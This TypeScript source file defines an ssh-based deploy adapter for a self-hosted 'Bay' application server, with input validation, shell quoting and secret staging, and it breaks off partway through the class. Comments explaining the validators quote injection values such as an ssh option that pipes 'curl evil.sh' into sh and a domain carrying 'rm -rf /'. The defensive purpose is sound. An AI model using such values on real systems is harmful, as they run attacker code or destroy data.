import { randomBytes } from "node:crypto";

import { $inject, $store, AlephaError } from "alepha";
import { buildOptions, BuildSlices, PackageManagerUtils } from "alepha/cli";
import { BuildManifestReader } from "alepha/cli";
import { EnvUtils, type RunnerMethod } from "alepha/command";
import { $logger } from "alepha/logger";
import { FileSystemProvider, ShellProvider } from "alepha/system";

import { infraOptions } from "../atoms/infraOptions.ts";
import {
  type BayEnvironmentOptions,
  bayEnvironmentOptionsSchema,
} from "../schemas/bayEnvironmentOptions.ts";
import {
  BAY_OWNED_SECRET_KEYS,
  EXCLUDED_SECRET_KEYS,
  resolveSecretKeySet,
  type SecretSelection,
  selectSecrets,
  undeclaredSecretsWarning,
} from "../secretKeys.ts";
import {
  InfraAdapter,
  type InfraContext,
  type InfraState,
  type SecretState,
} from "./InfraAdapter.ts";

/**
 * Deploys to Alepha Bay, a self-hosted application server on a machine you
 * own.
 *
 * **There is no credential here, and that is the design.** This drives the
 * `bay` CLI on the host through the machine's own `ssh` binary, and `bay` is
 * itself a thin client of a unix socket whose permissions the kernel enforces.
 * So authorization is two facts that already exist on the host: the SSH key
 * gets you a shell as some user, and that user's membership in the
 * `bay-control` group gets you the system Bay's socket (`0660`, at
 * `/run/bay/control.sock`). Nothing is stored under `~/.config`, nothing is
 * refreshed, and nothing can leak into a CI log. No root is needed.
 *
 * Every command is one of `bay apps ...`, through the `bay` shim on the
 * deploy user's PATH. What it deploys is what `alepha build` and
 * `alepha pack` emit: Bay reads `manifest.json` to decide what to provision,
 * which is why `provision` stays empty.
 */
export class BayAdapter extends InfraAdapter<BayEnvironmentOptions> {
  protected readonly manifestReader = $inject(BuildManifestReader);
  static readonly id = "bay";
  static readonly options = bayEnvironmentOptionsSchema;

  protected readonly slices = $inject(BuildSlices);
  protected readonly log = $logger();
  protected readonly fs = $inject(FileSystemProvider);
  protected readonly shell = $inject(ShellProvider);
  protected readonly pm = $inject(PackageManagerUtils);
  protected readonly envUtils = $inject(EnvUtils);
  // The workspace's resolved build configuration, read for one question only:
  // whether this app is a static site. See `build` and `secrets`.
  protected readonly buildOptions = $store(buildOptions);
  // Read for `infra().secrets.keys` alone  -  the explicit allowlist override,
  // the same one `CloudflareAdapter` honours.
  protected readonly options = $store(infraOptions);

  /**
   * The unix group Bay publishes its control socket to.
   *
   * The group the system Bay gives its socket to; `bay/install.sh`
   * creates it.
   */
  protected readonly controlGroup = "bay-control";

  /**
   * What an app name and an environment name are allowed to look like.
   *
   * Bay's own `NAME_PATTERN`: lowercase letters, digits and inner dashes, 63
   * at most. Anything else is refused before it reaches a command line (see
   * {@link assertSafe}).
   */
  protected readonly appKeyPattern = /^[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?$/;

  /**
   * A stack member's Bay name, `<stack>.<service>`: it comes back from the
   * Bay and goes onto a command line.
   */
  protected readonly memberNamePattern =
    /^[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?\.[A-Za-z0-9][A-Za-z0-9_.-]*$/;

  /**
   * A plain hostname. Deliberately excludes `*`: Bay answers ACME over HTTP-01
   * and TLS-ALPN, neither of which can prove a wildcard, so passing one through
   * would fail on the host with a certificate error naming nothing about this
   * configuration.
   */
  protected readonly hostnamePattern =
    /^[A-Za-z0-9]([A-Za-z0-9-]*[A-Za-z0-9])?(\.[A-Za-z0-9]([A-Za-z0-9-]*[A-Za-z0-9])?)*$/;

  /**
   * An ssh destination: `host`, `user@host`, or an alias from `~/.ssh/config`.
   *
   * The leading character is the load-bearing part. A value starting with `-`
   * is consumed by ssh as an OPTION rather than a destination, so a "host" of
   * `-oProxyCommand=curl evil.sh|sh` would execute before any remote shell
   * exists. OpenSSH has no reliable `--` terminator, so this pattern is the
   * defence.
   */
  protected readonly destinationPattern =
    /^[A-Za-z0-9_][A-Za-z0-9._-]*(@[A-Za-z0-9][A-Za-z0-9.-]*)?$/;

  /**
   * An absolute filesystem path for `BAY_SOCKET`, excluding shell
   * metacharacters.
   *
   * Anchored at both ends like the other patterns here: the value is quoted
   * before it reaches `ssh` (see {@link quote}) too, but validating it up
   * front is what still catches a future caller that forgets to.
   */
  protected readonly socketPathPattern = /^\/[\w./-]+$/;

  /**
   * The Bay this environment deploys to.
   *
   * A Bay is a machine someone owns, so unlike Cloudflare there is no global
   * destination to assume  -  it has to be configured. Passed to `ssh` verbatim,
   * so it may be an alias from `~/.ssh/config`, which is where a port, an
   * identity file or a jump host belong. `$BAY_HOST` wins so CI needs no edit
   * to a committed config.
   */
  protected host(ctx: InfraContext<BayEnvironmentOptions>): string {
    const configured = process.env.BAY_HOST || ctx.options.host;
    if (!configured) {
      throw new AlephaError(
        `No Bay host for environment "${ctx.env}". Set it in alepha.config.ts  -  ` +
          `infra({ environments: { ${ctx.env}: bay({ host: "deploy@bay.example.com" }) } })  -  ` +
          "or export BAY_HOST.",
      );
    }
    this.assertSafe("host", configured, this.destinationPattern);
    return configured;
  }

  /**
   * The absolute path to Bay's control socket on the host, when `bay` would
   * not find it by itself.
   *
   * Undefined is the normal case: a deploy user of the system Bay dials
   * `/run/bay/control.sock` with no help. A user-mode Bay run by another
   * user has its socket elsewhere, and a non-interactive ssh command reads
   * no shell profile to export `BAY_SOCKET` from, so {@link bayArgv} sets it
   * in front of every command instead.
   *
   * `$BAY_SOCKET` in this process's own environment overrides the config,
   * the same way `$BAY_HOST` overrides {@link host}.
   */
  protected socket(
    ctx: InfraContext<BayEnvironmentOptions>,
  ): string | undefined {
    const configured = process.env.BAY_SOCKET || ctx.options.socket;
    if (!configured) {
      return undefined;
    }
    this.assertSafe("control socket path", configured, this.socketPathPattern);
    return configured;
  }

  /**
   * What a stack name, and the environment of a stack, are allowed to look
   * like: Bay's `NAME_PATTERN` again, with no dot, because a member app is
   * named `<stack>.<service>`.
   */
  protected readonly stackKeyPattern = /^[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?$/;

  /**
   * A compose service name, as Compose allows it. It comes back from the Bay
   * and goes onto a command line, so it is checked like everything else.
   */
  protected readonly servicePattern = /^[A-Za-z0-9][A-Za-z0-9_.-]*$/;

  /**
   * The Bay stack this environment deploys into, or undefined for an app
   * deployed on its own.
   *
   * `$BAY_STACK` overrides the config, the same way `$BAY_HOST` overrides
   * {@link host}. With a stack the environment is the stack environment's
   * name too, so it is held to the same pattern: Bay would refuse it
   * otherwise, after the pack.
   */
  protected stack(
    ctx: InfraContext<BayEnvironmentOptions>,
  ): string | undefined {
    const configured = process.env.BAY_STACK || ctx.options.stack;
    if (!configured) {
      return undefined;
    }
    this.assertSafe("stack", configured, this.stackKeyPattern);
    this.assertSafe("stack environment", ctx.env, this.stackKeyPattern);
    return configured;
  }

  /**
   * How many replicas this environment asks Bay to run, or undefined to keep
   * the count the app runs at. `$BAY_REPLICAS` overrides the config, the same
   * way `$BAY_HOST` overrides {@link host}.
   */
  protected replicas(
    ctx: InfraContext<BayEnvironmentOptions>,
  ): number | undefined {
    const fromEnv = process.env.BAY_REPLICAS;
    const replicas =
      fromEnv !== undefined && fromEnv !== ""
        ? /^[0-9]+$/.test(fromEnv)
          ? Number(fromEnv)
          : Number.NaN
        : ctx.options.replicas;
    if (replicas === undefined) {
      return undefined;
    }
    if (!Number.isInteger(replicas) || replicas < 1 || replicas > 32) {
      throw new AlephaError(
        `$BAY_REPLICAS must be an integer from 1 to 32, not "${fromEnv}".`,
      );
    }
    if (replicas > 1 && this.slices.isStaticBuild(this.buildOptions)) {
      throw new AlephaError(
        `Environment "${ctx.env}" asks for ${replicas} replicas, but ${ctx.project} is a static site: ` +
          "Bay serves its files itself, with no process to copy. Remove `replicas` from this environment.",
      );
    }
    return replicas;
  }

  /**
   * Every app on the Bay, from `bay apps list --json`.
   *
   * Stack members are apps too, named `<stack>.<service>`, and carry their
   * stack, service, kind and, for an app service, the app it runs
   * (`stackApp`, its `x-lore.app`).
   */
  protected async listInstances(
    ctx: InfraContext<BayEnvironmentOptions>,
    host: string,
  ): Promise<BayInstance[]> {
    let answer: string;
    try {
      answer = await this.remote(
        ctx,
        this.bayArgv(ctx, ["apps", "list", "--json"]),
      );
    } catch (error) {
      throw this.explain(host, error);
    }
    let parsed: unknown;
    try {
      parsed = JSON.parse(answer.trim() || "[]");
    } catch {
      // Anything but JSON means something other than `bay apps list`
      // answered: a login banner, a shell error. Without this, `alepha infra
      // status` dies on a parse error naming neither Bay nor the host.
      throw new AlephaError(
        `Bay at ${host} answered \`bay apps list\` with something other than JSON: ${answer.slice(0, 300)}`,
      );
    }
    return Array.isArray(parsed) ? (parsed as BayInstance[]) : [];
  }

  /**
   * The service of `<stack>/<env>` that runs this app: the one whose
   * `x-lore: { app }` names it.
   *
   * Asked of the Bay rather than read from a local `compose.yml`: the file
   * applied on the host is the truth, and a stack deployed from Lore has no
   * copy in the app's repository. So the stack environment has to exist,
   * which is also what Bay needs before it accepts an artifact for it.
   */
  protected async stackService(
    ctx: InfraContext<BayEnvironmentOptions>,
    stack: string,
    host: string,
  ): Promise<BayInstance & { service: string }> {
    const target = `${stack}/${ctx.env}`;
    const services = (await this.listInstances(ctx, host)).filter(
      (instance) =>
        instance.stack === stack &&
        instance.env === ctx.env &&
        instance.serviceKind === "app",
    );
    const mine = services.filter(
      (instance) => instance.stackApp === ctx.project,
    );
    if (mine.length === 1 && mine[0].service) {
      this.assertSafe("service", mine[0].service, this.servicePattern);
      return mine[0] as BayInstance & { service: string };
    }
    if (mine.length > 1) {
      throw new AlephaError(
        `Stack ${target} on ${host} has ${mine.length} services running ${ctx.project} ` +
          `(${mine.map((instance) => instance.service).join(", ")}): one app is one service. ` +
          "Give each its own x-lore.app in compose.yml.",
      );
    }
    if (services.length === 0) {
      throw new AlephaError(
        `Stack ${target} on ${host} has no app service. Deploy the stack first ` +
          `(bay stacks deploy ${target} <folder>, or lore stack deploy), ` +
          `with a service carrying x-lore: { app: ${ctx.project} }.`,
      );
    }
    const named = services
      .map((instance) =>
        instance.stackApp
          ? `${instance.service} (${instance.stackApp})`
          : instance.service,
      )
      .join(", ");
    throw new AlephaError(
      `No service of stack ${target} on ${host} runs ${ctx.project}; its app services are ${named}. ` +
        `Set x-lore: { app: ${ctx.project} } on one of them and redeploy the stack.`,
    );
  }

  /**
   * Refuses a value that has no business on a command line.
   *
   * `ssh` joins its command arguments into ONE string and hands it to the
   * remote login shell, so the local argv-array form protects nothing on the
   * far side: a domain of `a.com; rm -rf /` would run as two commands. Values
   * are quoted as well (see {@link quote})  -  this is the half that still works
   * the day someone adds a field and forgets to quote it.
   *
   * The message names the value and the rule, because "invalid input" sends
   * the reader to the wrong file.
   */
  protected assertSafe(label: string, value: string, pattern: RegExp): void {
    if (!pattern.test(value)) {
      throw new AlephaError(
        `Refusing to put ${label} "${value}" on an ssh command line: it does not match ${pattern}. ` +
          "ssh hands its arguments to the remote login shell as a single string, so a value " +
          "carrying shell metacharacters would run as a command.",
      );
    }
  }

  /**
   * Makes one argument literal for the remote shell.
   *
   * The same rule `NodeShellProvider.buildShellCommand` uses: a plainly safe
   * token is left alone so logs and test assertions stay readable, and
   * everything else is single-quoted  -  nothing expands inside single quotes,
   * so `;`, backticks, `$(…)` and `|` cannot break out.
   */
  protected quote(value: string): string {
    if (/^[\w./:=@%,+-]+$/.test(value)) {
      return value;
    }
    return `'${value.replaceAll("'", `'\\''`)}'`;
  }

  /**
   * Runs one command on the Bay and returns what it printed.
   *
   * `BatchMode=yes` is not optional: without it a deploy in CI sits at a
   * passphrase prompt forever, and a hung prompt is indistinguishable from a
   * hung deploy. Everything else about the connection  -  port, identity, jump
   * host, multiplexing  -  is `~/.ssh/config`'s business, which is the whole
   * reason this shells out to `ssh` instead of speaking the protocol.
   */
  protected async remote(
    ctx: InfraContext<BayEnvironmentOptions>,
    argv: string[],
    options: { stdin?: Uint8Array } = {},
  ): Promise<string> {
    return await this.shell.run(
      [
        "ssh",
        "-o",
        "BatchMode=yes",
        this.host(ctx),
        argv.map((arg) => this.quote(arg)).join(" "),
      ],
      { capture: true, stdin: options.stdin },
    );
  }

  /**
   * Builds the argv for one `bay` command, with `BAY_SOCKET=<path>` in front
   * when a socket is configured for this environment: the remote shell reads
   * a leading assignment as the command's environment.
   *
   * `id -nG`, used by {@link login} to check group membership before ever
   * asking `bay` anything, is NOT a Bay command and is never built with this.
   */
  protected bayArgv(
    ctx: InfraContext<BayEnvironmentOptions>,
    args: string[],
  ): string[] {
    const socket = this.socket(ctx);
    return socket ? [`BAY_SOCKET=${socket}`, "bay", ...args] : ["bay", ...args];
  }

  /**
   * The hostnames this environment asks Bay to serve, canonical first.
   *
   * Repeatable AND comma-separated on Bay's side, because both shapes turn up:
   * a hand-typed apex plus `www`, and a value pasted out of a config file. One
   * `--domain` per host is the form that cannot be misparsed.
   *
   * Empty is the normal case: with no domain Bay composes
   * `<name>[-<env>].<baseDomain>` itself, so a workspace that configures
   * nothing still lands somewhere predictable.
   */
  protected domains(ctx: InfraContext<BayEnvironmentOptions>): string[] {
    const configured = ctx.options.domain;
    if (!configured) {
      return [];
    }
    return configured
      .split(",")
      .map((host) => host.trim())
      .filter(Boolean)
      .map((host) => {
        this.assertSafe("domain", host, this.hostnamePattern);
        return host;
      });
  }

  /**
   * Turns whatever `ssh` failed with into a sentence naming the fix.
   *
   * Ordered from the most specific text to the least, since several share
   * vocabulary:
   *
   * - The Go Bay's usage banner ("Alepha application server") means the host
   *   runs the Bay this adapter no longer drives.
   * - "Unknown command" or "Unknown flag" is a TypeScript Bay older than what
   *   was sent.
   * - Bay's own refusals ("no Bay answers at ...", "permission denied on
   *   ...") name the socket: a Bay that is not running, a wrong `socket`, or
   *   a user outside `bay-control`. They stay ahead of the ssh "Permission
   *   denied (publickey)" branch, which shares the words.
   * - A missing `bay` on PATH, worded by bash or dash.
   */
  protected explain(host: string, error: unknown): AlephaError {
    const detail = String(
      (error as { stderr?: string })?.stderr ||
        (error as Error)?.message ||
        error,
    ).trim();
    const upgrade =
      "Install or upgrade the TypeScript Bay on the host (bay/install.sh).";

    if (/Alepha application server/i.test(detail)) {
      return new AlephaError(
        `${host} runs the Go Bay, which this deploy no longer drives: it answered with its usage banner. ` +
          `${upgrade} (${detail.slice(0, 200)})`,
      );
    }
    if (/Unknown (command|flag)/i.test(detail)) {
      return new AlephaError(
        `Signed in to ${host}, but its \`bay\` does not know what it was sent, so it is older than this ` +
          `deploy. ${upgrade} Nothing was deployed: the release that was serving still is. (${detail.slice(0, 200)})`,
      );
    }
    if (/\bbackup policy: /i.test(detail)) {
      return new AlephaError(
        `${host} refused this environment's \`backup\` option: ${detail.slice(0, 300)}. ` +
          "Fix it in alepha.config.ts. Nothing was deployed: the release that was serving still is.",
      );
    }
    if (/no Bay answers at/i.test(detail)) {
      return new AlephaError(
        `Signed in to ${host}, but no Bay answers on the control socket \`bay\` dialed: it is not running, ` +
          "or it runs in user mode under another account. Start it (systemctl status bay), or set `socket` " +
          `for this environment in alepha.config.ts to the socket's path. (${detail})`,
      );
    }
    if (/permission denied on .*\.sock/i.test(detail)) {
      return new AlephaError(
        `Signed in to ${host}, but Bay's control socket refused that user: it is not in the ` +
          `"${this.controlGroup}" group. On the host: usermod -aG ${this.controlGroup} <user>, ` +
          `then open a new session. (${detail})`,
      );
    }
    if (/permission denied|publickey/i.test(detail)) {
      return new AlephaError(
        `${host} refused the SSH key. Add your public key to ~/.ssh/authorized_keys on the host, ` +
          `or point \`host\` at a ~/.ssh/config entry that uses the right one. (${detail})`,
      );
    }
    if (
      /command not found|no such file or directory|\bnot found\b/i.test(detail)
    ) {
      // The third alternative is for `dash`, whose login shell says
      // "bay: not found" rather than "command not found".
      return new AlephaError(
        `Signed in to ${host}, but \`bay\` is not on that user's PATH. The installer writes it to ` +
          "/usr/local/bin/bay; an ssh command runs a non-interactive shell, which reads a different " +
          `profile. ${upgrade} (${detail})`,
      );
    }
    return new AlephaError(`ssh to ${host} failed: ${detail}`);
  }

  /**
   * Checks the Bay answers before anything expensive happens.
   *
   * Probes with `bay apps list`, not `bay version`: `version` is a local
   * constant, printed without ever dialing the control socket, so a wrong
   * `socket`, a missing group membership or a stopped Bay would survive it
   * and only surface after a full build and pack. `apps list` is the
   * cheapest command that reaches the socket, and {@link inspect} already
   * parses its answer.
   *
   * Runs first in `up` precisely so a bad host costs a second rather than a
   * two-minute build.
   */
  async authenticate(
    ctx: InfraContext<BayEnvironmentOptions>,
    run: RunnerMethod,
  ): Promise<void> {
    const host = this.host(ctx);
    await run({
      name: `check ${host}`,
      handler: async () => {
        try {
          await this.remote(ctx, this.bayArgv(ctx, ["apps", "list", "--json"]));
        } catch (error) {
          throw this.explain(host, error);
        }
        this.log.info(`Reached ${host}: Bay's control socket answered.`);
      },
    });
  }

  /**
   * Reports whether the SSH key and the group membership are both in place.
   *
   * There is nothing to log into  -  this adapter stores no credential. The
   * group is checked FIRST, via `id -nG`: a direct, portable answer that does
   * not depend on the exact wording a denied dial happens to produce on this
   * OS, and it skips an ssh round trip to the control socket that would only
   * fail predictably anyway. Only once that passes does this touch the
   * socket at all, with `bay apps list`, the same probe {@link authenticate}
   * uses  -  so the closing message is actually earned rather than inferred
   * from `id -nG` alone.
   */
  async login(
    ctx: InfraContext<BayEnvironmentOptions>,
    run: RunnerMethod,
  ): Promise<void> {
    const host = this.host(ctx);
    await run({
      name: `check ${host}`,
      handler: async () => {
        let groups: string;
        try {
          groups = await this.remote(ctx, ["id", "-nG"]);
        } catch (error) {
          throw this.explain(host, error);
        }
        if (!groups.trim().split(/\s+/).includes(this.controlGroup)) {
          throw new AlephaError(
            `Reached ${host}, but that user is not in the "${this.controlGroup}" group, so Bay's ` +
              `control socket is unreachable. On the host: usermod -aG ${this.controlGroup} <user>, ` +
              "then open a new session.",
          );
        }

        try {
          await this.remote(ctx, this.bayArgv(ctx, ["apps", "list", "--json"]));
        } catch (error) {
          throw this.explain(host, error);
        }
        this.log.info(
          `Reached ${host}, and that user's membership in "${this.controlGroup}" reaches Bay's ` +
            "control socket  -  deploys will be accepted.",
        );
      },
    });
  }

  /**
   * Refuses, honestly.
   *
   * Doing nothing quietly would be worse: the user would believe access had
   * been revoked. SSH keys are not Alepha's to revoke, so this says where they
   * actually live.
   */
  async logout(
    ctx: InfraContext<BayEnvironmentOptions>,
    _run: RunnerMethod,
  ): Promise<void> {
    const host = this.host(ctx);
    throw new AlephaError(
      `Nothing to log out of  -  this adapter stores no credential. Access to ${host} is your SSH ` +
        "key: remove the public key from ~/.ssh/authorized_keys on the host to revoke it, or drop " +
        `the user from the "${this.controlGroup}" group to stop deploys without closing the account.`,
    );
  }

  /**
   * Composes an `alepha` CLI invocation for whatever package manager the
   * project actually uses.
   *
   * `yarn` was hardcoded, so deploying an npm, pnpm or bun workspace failed at
   * the build step with the package manager's own error  -  for one downstream
   * app, a yarn complaint about a lockfile that does not exist because the
   * project has a `package-lock.json`. Nothing in the message mentioned Bay,
   * the adapter, or yarn being an assumption.
   *
   * Each manager has its own way to run a binary out of `node_modules/.bin`,
   * and only yarn takes it bare. `npm run alepha` was the first attempt at this
   * and is wrong for a different reason: `run` looks for a package.json SCRIPT
   * named `alepha`, which an app has no reason to declare.
   */
  protected async cli(
    ctx: InfraContext<BayEnvironmentOptions>,
    args: string,
  ): Promise<string> {
    const pm = await this.pm.getPackageManager(ctx.root);
    switch (pm) {
      case "yarn":
        return `yarn alepha ${args}`;
      case "pnpm":
        return `pnpm exec alepha ${args}`;
      case "bun":
        return `bunx alepha ${args}`;
      default:
        return `npx alepha ${args}`;
    }
  }

  /**
   * Builds the artifact Bay consumes.
   *
   * `--runtime node` and nothing else. A workerd bundle is resolved against
   * Cloudflare's export conditions and has no node-runnable entry point, so Bay
   * refuses it at deploy time: better to never produce one.
   */
  async build(
    ctx: InfraContext<BayEnvironmentOptions>,
    run: RunnerMethod,
  ): Promise<void> {
    if (ctx.prebuilt) {
      // Nothing target-specific to regenerate: there is no wrangler.jsonc
      // equivalent, because everything Bay needs is already in the manifest.
      return;
    }
    /*
      `node` is forced rather than inherited, and that is deliberate: a
      workerd slice is resolved against Cloudflare's export conditions and
      leaves no entry point node can run, so a workspace configured for
      Cloudflare would otherwise deploy to Bay, fail to boot, and report only
      "never became ready".

      `static` is the one declaration that must survive, because it is not a
      different way of building a server: it is the absence of one. Forcing a
      node slice over it built a server bundle for a site that has no process,
      shipped it, and left Bay to spawn it.

      ⚠️ It is now a RUNTIME rather than a target, and it narrows rather than
      replaces: a workspace declaring `["node", "workerd"]` would pack both
      slices, and Bay would take the node one correctly, but the workerd half is
      megabytes Bay never runs. Naming one keeps the artifact the size of
      what it is for.
    */
    const runtime = this.runtime(ctx);

    await run({
      name: "build (bay)",
      handler: async () => {
        await this.shell.run(
          await this.cli(ctx, `build --runtime=${runtime}`),
          { root: ctx.root },
        );
      },
    });
  }

  /**
   * The one slice this environment ships: `static` for a static site, else
   * the server runtime `bay({ runtime })` names, `node` by default.
   */
  protected runtime(
    ctx: InfraContext<BayEnvironmentOptions>,
  ): "node" | "bun" | "static" {
    if (this.slices.isStaticBuild(this.buildOptions)) {
      return "static";
    }
    return ctx.options?.runtime === "bun" ? "bun" : "node";
  }

  /**
   * Bay packs an existing node, bun or static artifact and never bundles
   * here. The slice must be the one this environment ships.
   */
  protected async validateDeployArtifact(ctx: InfraContext): Promise<void> {
    const wanted = this.runtime(ctx as InfraContext<BayEnvironmentOptions>);
    try {
      const dist = this.fs.join(ctx.root, "dist");
      const manifest = await this.manifestReader.read(
        this.fs.join(dist, "manifest.json"),
      );
      const slice = manifest.runtimes.find(
        (entry) =>
          entry.runtime === wanted ||
          (wanted !== "static" && entry.runtime === "static"),
      );
      if (
        !slice ||
        (slice.runtime !== "static" &&
          (!slice.entry ||
            !(await this.fs.exists(this.fs.join(dist, slice.entry))))) ||
        (slice.runtime === "static" &&
          !(await this.fs.exists(this.fs.join(dist, "public"))))
      ) {
        throw new AlephaError(
          `Missing supported ${wanted === "bun" ? "bun" : "node"}/static artifact.`,
        );
      }
    } catch (error) {
      throw new AlephaError(
        `Cannot deploy the local Bay artifact: ${error instanceof Error ? error.message : String(error)} Build it with alepha build --runtime ${wanted === "bun" ? "bun" : "node"} (or static), or run alepha deploy for the full pipeline.`,
      );
    }
  }

  /**
   * The slice to name with `bay apps deploy --runtime`, when Bay would not
   * take it on its own: Bay runs the first node or bun slice in declared
   * order, so a universal `dist/` (node, workerd, bun) deployed to a
   * `bay({ runtime: "bun" })` environment has to say `bun`. Undefined when
   * the declared order already lands on it.
   */
  protected async sliceToName(
    ctx: InfraContext,
  ): Promise<"node" | "bun" | undefined> {
    const wanted = this.runtime(ctx as InfraContext<BayEnvironmentOptions>);
    if (wanted === "static") {
      return undefined;
    }
    const path = this.fs.join(ctx.root, "dist", "manifest.json");
    if (!(await this.fs.exists(path))) {
      return undefined;
    }
    const manifest = await this.manifestReader.read(path);
    const first = manifest.runtimes.find(
      (entry) => entry.runtime === "node" || entry.runtime === "bun",
    );
    return first && first.runtime !== wanted ? wanted : undefined;
  }

  /**
   * Packs the artifact and pipes it into `bay apps deploy -` in one ssh
   * invocation.
   *
   * With a `stack`, into the app's service of that stack environment, the
   * Bay app `<stack>.<service>`: only that service is redeployed, blue/green,
   * and it keeps its `x-lore.app`.
   *
   * Piped rather than staged: `scp` to a temp path would double the artifact on
   * the host's disk, leave litter behind when a deploy dies mid-way, and cost
   * three round trips instead of one.
   */
  async deploy(
    ctx: InfraContext<BayEnvironmentOptions>,
    run: RunnerMethod,
  ): Promise<string | undefined> {
    const host = this.host(ctx);
    this.assertSafe("app name", ctx.project, this.appKeyPattern);
    this.assertSafe("environment", ctx.env, this.appKeyPattern);
    // Validated before `pack` runs: two minutes of work must not precede a
    // rejection that was knowable from the config alone. `socket`'s result
    // is discarded here: it exists purely to validate early; `bayArgv`
    // below re-derives it once there is something to deploy.
    const stack = this.stack(ctx);
    const domains = this.domains(ctx);
    this.socket(ctx);
    const backupPolicy = this.backupPolicy(ctx);
    const limits = this.limits(ctx);
    let replicas = this.replicas(ctx);

    await this.validateDeployArtifact(ctx);
    const slice = await this.sliceToName(ctx);

    // In a stack, the target is the service that runs this app, asked of the
    // Bay before the pack for the same reason: a stack that is not there, or
    // names no service for this app, is knowable without building anything.
    let name = ctx.project;
    if (stack) {
      const member = await this.stackService(ctx, stack, host);
      const service = member.service;
      name = `${stack}.${service}`;
      if (member.stackReplicas) {
        // The compose file's count wins: Bay keeps it on this deploy and
        // the next stack deploy would put it back anyway.
        if (replicas !== undefined && replicas !== member.stackReplicas) {
          this.log.warn(
            `Not passing replicas ${replicas}: ${stack}/${ctx.env}/${service} sets x-lore.replicas ` +
              `${member.stackReplicas} in its compose file, which wins. Change it there to scale.`,
          );
        }
        replicas = undefined;
      }
      this.assertSafe("stack member", name, this.memberNamePattern);
      if (domains.length > 0) {
        // Not passed: a stack service is routed by its stack, and a domain
        // set on the member would be replaced by the next stack deploy.
        this.log.info(
          `Not passing domain ${domains.join(", ")}: ${stack}/${ctx.env}/${service} is routed by its stack ` +
            "(x-lore.routes, or bay stacks route on the host).",
        );
      }
    }

    let artifact = "";
    await run({
      name: "pack",
      handler: async () => {
        // `--name` rather than letting `pack` derive it: left alone it names
        // the artifact after `package.json`, which `infra({ name })` is
        // free to differ from. Safe to interpolate: `assertSafe` cleared
        // `ctx.project` above, and `pack` re-validates.
        await this.shell.run(
          await this.cli(ctx, `pack --name ${ctx.project}`),
          { root: ctx.root },
        );
        artifact = this.fs.join(ctx.root, `${ctx.project}-latest.tar.zst`);
        if (!(await this.fs.exists(artifact))) {
          throw new AlephaError(`\`alepha pack\` produced no ${artifact}.`);
        }
      },
    });

    // The app's own secrets ride along with the artifact (see `secrets()` for
    // why this is not a second command). A static site is skipped: it has no
    // process and no `.env`.
    const secretsPath = this.slices.isStaticBuild(this.buildOptions)
      ? undefined
      : await this.stageSecrets(ctx, run);

    let url: string | undefined;
    await run({
      name: `deploy → ${host}`,
      handler: async () => {
        const args = [
          "apps",
          "deploy",
          "-",
          "--name",
          name,
          "--env",
          ctx.env,
          "--json",
        ];
        if (!stack) {
          for (const domain of domains) {
            args.push("--domain", domain);
          }
        }
        if (secretsPath) {
          args.push("--secrets-file", secretsPath);
        }
        if (backupPolicy) {
          args.push("--backup-policy", backupPolicy);
        }
        if (slice) {
          args.push("--runtime", slice);
        }
        if (replicas !== undefined) {
          args.push("--replicas", String(replicas));
        }

        let answer: string;
        try {
          // `new Uint8Array(...)` copies the buffer `readFile` already holds,
          // so peak memory here is roughly twice the artifact's size. Fine at
          // the ~10 MB an Alepha bundle plus migrations typically is.
          answer = await this.remote(ctx, this.bayArgv(ctx, args), {
            stdin: new Uint8Array(await this.fs.readFile(artifact)),
          });
        } catch (error) {
          throw this.explain(host, error);
        } finally {
          // `bay` reads the file as the deploying user and leaves it: it is
          // plaintext credentials, so it goes whatever happened. Best-effort
          // and silent, so a failed `rm` never replaces the deploy's error.
          if (secretsPath) {
            await this.sweepSecrets(ctx, secretsPath);
          }
        }
        url = this.deployedUrl(answer);
        const source = this.appSecretSource(answer);
        if (source) {
          this.log.info(`APP_SECRET: ${source}`);
        }
        const warning = this.deployWarning(answer);
        if (warning) {
          this.log.warn(warning);
        }
      },
    });

    if (limits.length > 0) {
      await run({
        name: `limits → ${name}/${ctx.env}`,
        handler: async () => {
          try {
            await this.remote(
              ctx,
              this.bayArgv(ctx, [
                "apps",
                "harden",
                `${name}/${ctx.env}`,
                ...limits,
              ]),
            );
          } catch (error) {
            throw this.explain(host, error);
          }
        },
      });
    }
    return url;
  }

  /**
   * The environment's `memory` and `pids` as `bay apps harden` flags, applied
   * after every deploy so the limits live in the app's config, not on the
   * host. Empty when neither is set: Bay's own defaults stand.
   */
  protected limits(ctx: InfraContext<BayEnvironmentOptions>): string[] {
    const flags: string[] = [];
    if (ctx.options.memory) {
      this.assertSafe("memory", ctx.options.memory, /^(default|[0-9]+[kmg])$/);
      flags.push("--memory", ctx.options.memory);
    }
    if (ctx.options.pids !== undefined) {
      flags.push("--pids", String(ctx.options.pids));
    }
    return flags;
  }

  /**
   * The environment's `backup` option as the JSON `--backup-policy` takes,
   * or `undefined` when there is none to send.
   *
   * Inline rather than staged like the secrets: it is no secret, and `quote`
   * single-quotes it for the remote shell. Bay decodes it strictly and
   * applies its own bounds for an app's layer, so its refusal (see
   * {@link explain}) is the authoritative check; the schema only catches the
   * shape.
   *
   * Refused for a static site rather than dropped: it has no process and no
   * database, so a policy there is a config mistake worth hearing about.
   */
  protected backupPolicy(
    ctx: InfraContext<BayEnvironmentOptions>,
  ): string | undefined {
    const backup = ctx.options.backup;
    if (!backup || Object.keys(backup).length === 0) {
      return undefined;
    }
    if (this.slices.isStaticBuild(this.buildOptions)) {
      throw new AlephaError(
        `Environment "${ctx.env}" sets \`backup\`, but ${ctx.project} is a static site: it has no ` +
          "database for Bay to back up. Remove `backup` from this environment in alepha.config.ts.",
      );
    }
    return JSON.stringify(backup);
  }

  /**
   * Where a deploy's secrets wait on the host, for the seconds between being
   * written and being consumed.
   *
   * `/tmp`, written by the deploying user over ssh and read by the same user's
   * `bay apps deploy`, which hands the values to Bay over its socket. The
   * name is 16 random bytes, which is the real defence: a predictable path
   * on a shared box can be pre-created by another user as a symlink, and
   * `cat >` would write the secrets straight through it.
   */
  protected secretsPath(): string {
    return `/tmp/.bay-secrets-${randomBytes(16).toString("hex")}`;
  }

  /**
   * The shape a staged secrets path is allowed to have.
   *
   * The value is generated a few lines above, so this can never fire today.
   * It is here for the day someone makes the directory configurable: the path
   * goes into a remote shell command that is deliberately NOT argv-quoted (see
   * {@link stageSecrets}), and this is what stands in for the quoting.
   */
  protected readonly secretsPathPattern = /^\/tmp\/\.bay-secrets-[0-9a-f]{32}$/;

